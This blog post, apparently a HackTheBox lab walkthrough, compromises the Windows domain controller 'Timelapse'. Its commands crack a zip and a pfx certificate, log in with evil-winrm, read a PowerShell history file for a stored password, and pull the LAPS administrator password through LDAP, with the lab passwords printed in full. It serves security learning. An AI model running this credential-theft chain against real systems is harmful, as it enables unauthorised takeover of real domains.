---
title: "Hackthebox Timelapse Walkthrough"
description: "Hackthebox Timelapse Walkthrough"
date: 2026-12-28 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Timelapse,Walkthrough,Windows]
image :
    path : /assets/img/timelapse/banner.png
---

- Timelapse is a Windows Easy Level Machine . an anonymous SMB share hands me a password protected zip holding a pfx certificate , so i crack the zip , crack the pfx , and pull out the certificate and key to log in over WinRM with SSL as legacyy . a PowerShell history file leaks the svc_deploy password , and that account can read the LAPS managed administrator password straight out of LDAP , which i use to log in as Administrator and grab both flags .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows a domain controller for timelapse.htb , with WinRM over SSL on 5986 standing out .

```
nmap -sC -sV -p- 10.129.3.110 --min-rate=5000
```

```
53/tcp    open  domain
88/tcp    open  kerberos-sec
389/tcp   open  ldap          Domain: timelapse.htb
445/tcp   open  microsoft-ds
5986/tcp  open  ssl/wsmans    commonName=dc01.timelapse.htb
```

Listing SMB shares anonymously shows a non default Shares share .

```
smbclient -N -L //10.129.3.110
```

```
	Shares          Disk      
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

The Shares share has a Dev folder with a winrm backup zip and a HelpDesk folder full of LAPS documentation , which is already a strong hint for later .

```
smbclient -N //10.129.3.110/shares
smb: \> recurse ON ; prompt OFF ; mget *
```

The zip is password protected , so i crack it with john .

```
zip2john winrm_backup.zip >> hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

```
supremelegacy    (winrm_backup.zip/legacyy_dev_auth.pfx)
```

Inside is a pfx certificate that is itself encrypted , so i crack that too .

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash2.txt
```

```
thuglegacy       (legacyy_dev_auth.pfx)
```

I extract the certificate and private key from the pfx , then use them to authenticate over WinRM with SSL as legacyy . 5986 is WinRM over SSL , and evil-winrm takes the cert and key with `-c` and `-k` .

```
openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out legacyy_cert.pem
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out legacyy_key.pem -nodes
evil-winrm -i 10.129.3.110 -c legacyy_cert.pem -k legacyy_key.pem -S
```

```
*Evil-WinRM* PS C:\Users\legacyy\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

Checking the PowerShell console history for legacyy reveals a stored credential for the svc_deploy account .

```
type C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

```
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
```

Those creds are valid , and BloodHound shows svc_deploy is in the LAPS_Readers group , meaning it can read the LAPS managed local administrator password from LDAP . i pull it directly with bloodyAD .

```
bloodyad --host 10.129.3.110 -d timelapse.htb -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd
```

```
ms-Mcs-AdmPwd: QDfq63ztx%93-C1b[8PX5U;w
```

With the LAPS administrator password i log in over WinRM as Administrator . the root flag lives on the TRX user's desktop , which the administrator can read .

```
evil-winrm -i 10.129.3.110 -u Administrator -p 'QDfq63ztx%93-C1b[8PX5U;w' -S
*Evil-WinRM* PS C:\Users\TRX\Desktop> type root.txt
```

![](/assets/img/timelapse/20260622111421.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
